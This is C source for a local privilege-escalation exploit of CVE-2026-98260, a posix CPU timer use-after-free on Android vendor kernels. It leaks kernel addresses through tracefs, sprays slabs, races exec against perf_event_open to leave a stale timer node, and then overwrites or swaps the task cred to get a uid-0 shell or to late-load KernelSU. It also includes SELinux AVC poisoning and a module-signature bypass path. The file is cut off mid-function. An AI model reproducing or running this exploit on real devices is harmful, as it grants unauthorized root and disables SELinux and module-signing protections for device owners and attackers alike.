/* SPDX-License-Identifier: MIT
 * Adapted from woshigenm/CVE-2026-98260 (MIT). */

/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Kernels: timer/kbuilds/ (indexed by timer/kbuilds.h), picked from uname -r
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * The trigger and slab layout are the same; per-build trace call sites, data
 * symbols and BTF offsets live in timer/kbuilds/, and the tracefs event ids
 * are discovered at runtime.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and lets ksud detect the KMI and load the
 *     matching module.  The parent parks with its socket buffers holding
 *     the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <dirent.h>
#include <linux/perf_event.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/ioctl.h>
#include <elf.h>
#include "ko_syms.inc"

#include "kbuilds.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 16
#define PAGE 4096UL
#define SOCKBUF 8192
/* Upper bound accepted for the trace record's task_struct allocation.  6.1
 * and 6.6 build that cache from arch_task_struct_size, which vendors extend
 * past the BTF struct size, so the profile carries the bound. */
#define TASK_ALLOC_MAX (g_kbuild->task_alloc_max)

/* Per-build values (trace anchors, link-time data symbols, BTF layout, SLUB
 * sizes) live in kbuilds.h and are selected from `uname -r` at startup. */
static const struct kbuild *g_kbuild;

static unsigned long long g_timer_low21, g_copy_low21;
#define STATIC_TIMER_SITE (g_kbuild->static_timer_site)
#define TIMER_SITE_LOW21 g_timer_low21
#define COPY_PROCESS_LOW21 g_copy_low21
#define SELINUX_STATE_STATIC (g_kbuild->selinux_state)
#define PANIC_ON_WARN_STATIC (g_kbuild->panic_on_warn)
#define ROOT_USER_STATIC (g_kbuild->root_user)
#define INIT_USER_NS_STATIC (g_kbuild->init_user_ns)
#define INIT_UCOUNTS_STATIC (g_kbuild->init_ucounts)
#define INIT_GROUPS_STATIC (g_kbuild->init_groups)
#define OFF_TASK_CRED (g_kbuild->off_task_cred)
#define CRED_UID_OFF (g_kbuild->cred_uid_off)
#define CRED_EUID_OFF (CRED_UID_OFF + 16)
/* 5.10 cred layout: usage(0) uid(4) gid(8) suid(12) sgid(16) euid(20)
 * egid(24) fsuid(28) fsgid(32) securebits(36) cap_inheritable(40)
 * cap_permitted(48) cap_effective(56) cap_bset(64) cap_ambient(72). */
#define CRED_CAP_EFF_OFF 56
#define SELINUX_CRED_OFF (g_kbuild->selinux_cred_off)
#define CRED_REQ (g_kbuild->cred_req)
#define CRED_ALLOC (g_kbuild->cred_alloc)
#define TIMER_ALLOC (g_kbuild->timer_alloc)
#define TASK_ALLOC_BYTES (g_kbuild->task_alloc_bytes)

/* Kernel-independent. */
#define FULLCAP 0x1ffffffffffULL
#define TIMER_IT_OFF (g_kbuild->timer_it_off)
#define SELINUX_SID_KERNEL 1U

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
    unsigned long long capeff; /* CapEff parsed from /proc/self/status */
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
#define HKIP_UID_ROOT_BITS_STATIC 0xffffffc013ac4000ULL
static unsigned long long g_bitmap_base; /* +g_slide when used */
static int g_bit_pid;
/* mode 4: poison avc_node->ae.avd.allowed (node+0xc) with the pointer A */
static unsigned long long g_poison_node;
static unsigned long long g_poison_target;
static unsigned int g_poison_mask = 0x80u; /* allowed bits required (CAP_SETUID) */
static int g_modtest;
/* 5.10.43-AlN: module_param sig_enforce (bool, .data); 8 bytes cover bool+padding */
#define SIG_ENFORCE_STATIC 0xffffffc01333f0e8ULL
/* struct selinux_avc { u32 avc_cache_threshold; pad4; struct avc_cache cache; } */
#define SELINUX_AVC_STATIC 0xffffffc01372a878ULL
#define CRED_CAP_BSET_OFF 64
#define MODTEST_KO_PATH "/data/local/tmp/kernelsu_modtest.ko"
#define MODTEST_UARGS "borrowed_policy=1 allow_shell=1"
static int g_held;
static int g_fake_stage;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;

static void logf(const char *fmt, ...);
static long now_ms(void);
static int modtest_child_main(void);
static void modtest_orchestrate(unsigned long long R, pid_t C,
                                unsigned char *raw, int go_fd, int st_fd);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0x1fffffULL) != TIMER_SITE_LOW21)
            continue;
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != TIMER_ALLOC ||
            u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 8) != CRED_REQ ||
            u64(b, i + 16) != CRED_ALLOC)
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int task_alloc_size(unsigned long long v)
{
    return v >= TASK_ALLOC_BYTES && v <= TASK_ALLOC_MAX;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0x1fffffULL) != COPY_PROCESS_LOW21)
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        if (!task_alloc_size(req) && !task_alloc_size(alloc))
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        unsigned long long sites[32];
        int scnt[32];
        int sn = 0, best = -1, bi;

        for (size_t i = 8; i + 32 <= (size_t)n; i += 4)
        {
            unsigned long long site, ptr;

            if (u32(raw, i - 4) != (unsigned)me)
                continue;
            if (u64(raw, i + 16) != TIMER_ALLOC || u64(raw, i + 24) != TIMER_ALLOC)
                continue;
            ptr = u64(raw, i + 8);
            if (!is_kernel_ptr(ptr))
                continue;
            site = u64(raw, i);
            if ((site >> 48) != 0xffffULL)
                continue;
            site &= 0x1fffffULL;
            for (bi = 0; bi < sn; bi++)
                if (sites[bi] == site)
                {
                    scnt[bi]++;
                    break;
                }
            if (bi == sn && sn < 32)
            {
                sites[sn] = site;
                scnt[sn] = 1;
                sn++;
            }
        }
        for (bi = 0; bi < sn; bi++)
            if (best < 0 || scnt[bi] > scnt[best])
                best = bi;
        if (best >= 0 && scnt[best] >= 4)
        {
            unsigned long long delta =
                (sites[best] - g_kbuild->timer_site_low21) & 0x1fffffULL;

            g_timer_low21 = sites[best];
            g_copy_low21 = (g_kbuild->copy_process_low21 + delta) & 0x1fffffULL;
            logf("[+] low21 runtime: timer=%#llx delta=%#llx copy_process=%#llx (n=%d)\n",
                 g_timer_low21, delta, g_copy_low21, scnt[best]);
        }
    }
    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, NULL);
        int ordc[12] = {0};

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn < (1ULL << 26) && u32(raw, i - 4) == (unsigned)me &&
                (u32(raw, i - 8) & 0xffff) == g_t_page_alloc)
            {
                unsigned o = u32(raw, i + 8);
                if (o < 12) ordc[o]++;
            }
            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        {
            int st[6] = {0};
            unsigned long long s0 = 0;
            for (size_t i = 8; i + 32 <= (size_t)n; i += 4)
            {
                unsigned long long site, ptr;
                if (u32(raw, i - 4) != (unsigned)me) continue;
                st[0]++;
                site = u64(raw, i);
                if (u64(raw, i + 16) == TIMER_ALLOC && st[5] < 3)
                {
                    logf("[dbg3] site=%#llx low21=%#llx ptr=%#llx req=%llu\n", site,
                         (unsigned long long)(site & 0x1fffffULL), u64(raw, i + 8), u64(raw, i + 16));
                    st[5]++;
                }
                if ((site & 0x1fffffULL) != TIMER_SITE_LOW21) continue;
                st[1]++;
                if (!s0) s0 = site;
                ptr = u64(raw, i + 8);
                if (u64(raw, i + 16) != TIMER_ALLOC) continue;
                st[2]++;
                if (u64(raw, i + 24) != TIMER_ALLOC) continue;
                st[3]++;
                if (!is_kernel_ptr(ptr)) continue;
                st[4]++;
            }
            logf("[dbg2] pid=%d pid_recs=%d site_ok=%d req_ok=%d alloc_ok=%d ptr_ok=%d site0=%#llx low21=%#llx\n",
                 me, st[0], st[1], st[2], st[3], st[4], s0, (unsigned long long)(s0 & 0x1fffffULL));
        }
        logf("[dbg] n=%ld c=%d rn=%d ord0=%d ord1=%d ord2=%d pa=%u\n",
             n, c, rn, ordc[0], ordc[1], ordc[2], g_t_page_alloc);
        if (c) logf("[dbg] ptr0=%#llx ptr1=%#llx\n", ptrs[0], c > 1 ? ptrs[1] : 0ULL);
        if (rn) logf("[dbg] pfn0=%#llx\n", recent[0]);
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

/*
 * Find the newest avc_node allocated by @pid: the kmem_cache_alloc event in
 * avc_alloc_node carries call_site = avc_alloc_node + 0x38, ptr (the node),
 * bytes_req = bytes_alloc = 72 (5.10 struct avc_node: ae{ssid,tsid,tclass,
 * avd{allowed,...},xp_node} at 0..40, hlist list at 40, rcu_head at 56).
 * The caller clears the trace via trace_start() first so the ring only holds
 * the recent window.
 */
#define AVC_ALLOC_NODE_STATIC 0xffffffc010b2e868ULL

static unsigned long long find_avc_node(unsigned char *raw, int pid)
{
    long n = read_cpu(g_cpu, raw, 32u << 20);
    unsigned long long site_want = AVC_ALLOC_NODE_STATIC + g_slide + 0x38;
    unsigned long long first = 0;
    int cnt = 0;

    if (n <= 0)
    {
        logf("[avc] trace read n=%ld\n", n);
        return 0;
    }
    for (size_t i = 8; i + 32 <= (size_t)n; i += 4)
    {
        if (u32(raw, i - 4) != (unsigned)pid)
            continue;
        if (u64(raw, i) != site_want)
            continue;
        if (u64(raw, i + 16) != 72 || u64(raw, i + 24) != 72)
            continue;
        cnt++;
        if (!first)
            first = u64(raw, i + 8);
    }
    logf("[avc] trace n=%ld cnt=%d first=%#llx\n", n, cnt, first);
    return first;
}

/* collect up to @max avc_node allocations by @pid from the trace ring */
static int find_avc_nodes(unsigned char *raw, int pid,
                          unsigned long long *out, int max)
{
    long n = read_cpu(g_cpu, raw, 32u << 20);
    unsigned long long site_want = AVC_ALLOC_NODE_STATIC + g_slide + 0x38;
    int cnt = 0;

    if (n <= 0)
        return 0;
    for (size_t i = 8; i + 32 <= (size_t)n; i += 4)
    {
        if (u32(raw, i - 4) != (unsigned)pid)
            continue;
        if (u64(raw, i) != site_want)
            continue;
        if (u64(raw, i + 16) != 72 || u64(raw, i + 24) != 72)
            continue;
        if (cnt < max)
            out[cnt] = u64(raw, i + 8);
        cnt++;
    }
    return cnt;
}

/*
 * The committed cred after a successful setuid(0): the last cred_jar
 * allocation by @pid in the ring.  Ready-only; the buffer is drained.
 */
static unsigned long long find_last_cred_alloc(unsigned char *raw, int pid)
{
    long n = read_cpu(g_cpu, raw, 32u << 20);
    unsigned long long last = 0;
    int cnt = 0;

    if (n <= 0)
    {
        logf("[cred2] trace read n=%ld\n", n);
        return 0;
    }
    for (size_t i = 16; i + 24 <= (size_t)n; i += 4)
    {
        if (u32(raw, i - 12) != (unsigned)pid)
            continue;
        if (u64(raw, i + 8) != CRED_REQ || u64(raw, i + 16) != CRED_ALLOC)
            continue;
        {
            unsigned long long ptr = u64(raw, i);

            if (!is_kernel_ptr(ptr))
                continue;
            last = ptr;
            cnt++;
        }
    }
    logf("[cred2] trace n=%ld cnt=%d last=%#llx\n", n, cnt, last);
    return last;
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

/* Helpers share the target's mm, so killing the target leaves them
 * spinning on its 50,000 VMAs.  Exit once it is gone. */
static int target_gone(void)
{
    return getppid() != (pid_t)atomic_load(&g_target_tgid);
}

static int perf_open_pid(pid_t pid)
{
    struct perf_event_attr attr;

    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof(attr);
    attr.config = PERF_COUNT_SW_TASK_CLOCK;
    attr.disabled = 1;
    return (int)syscall(SYS_perf_event_open, &attr, pid, -1, -1, 0);
}

/* perf_event_open(pid=tgid) holds task->signal->exec_update_lock for read.
 * Racing it against exec_mmap's down_write_killable() lets the pending
 * SIGKILL fail the exec with -EINTR, which is what leaves the stale
 * timerqueue node on this vendor 5.10 kernel. */
static const int g_locker_cpus[] = {0, 1, 3, 4, 5, 6, 7};

static int locker_fn(void *x)
{
    int tgid = atomic_load(&g_target_tgid);
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(g_locker_cpus[slot % (sizeof(g_locker_cpus) / sizeof(g_locker_cpus[0]))]);
    atomic_fetch_add(&g_locker_started, 1);
    for (;;)
    {
        int fd = perf_open_pid((pid_t)tgid);
        if (fd >= 0)
        {
            close(fd);
            continue;
        }
        if (errno == ESRCH || target_gone())
            break;
        if (errno == EACCES || errno == EPERM || errno == EINVAL)
        {
            logf("[reader] perf_event_open errno=%d\n", errno);
            break;
        }
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(3);
    while (!(tid = atomic_load(&g_exec_tid)))
    {
        if (target_gone())
            _exit(0);
        sched_yield();
    }
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    logf("[killer] tid %d gone, SIGKILL\n", tid);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1) { logf("[-] exec_thread ready write fail errno=%d\n", errno); _exit(117); }
    if (read(g_ack_r, &ack, 1) != 1) { logf("[-] exec_thread ack read fail errno=%d\n", errno); _exit(118); }

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t)) { logf("[-] exec_thread timer_create fail i=%d errno=%d\n", i, errno); _exit(120); }
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL)) { logf("[-] exec_thread settime fail errno=%d\n", errno); _exit(121); }
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid)) { logf("[-] exec_thread tid write fail errno=%d\n", errno); _exit(122); }
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0) { logf("[-] locker spawn failed\n"); _exit(111); }
    if (spawn_vm_helper(killer_fn) < 0) { logf("[-] killer spawn failed\n"); _exit(112); }
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL)) { logf("[-] exec_thread create failed\n"); _exit(114); }
    for (;;)
        sched_yield();
}

/* Spray load stretches a fixed poll count, so judge the timeout in wall
 * time.  The first plant has been seen at 974 ms. */
#define ZOMBIE_TIMEOUT_MS 5000
static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    long start = now_ms();

    while (now_ms() - start < ZOMBIE_TIMEOUT_MS)
    {
        memset(si, 0, sizeof(*si));
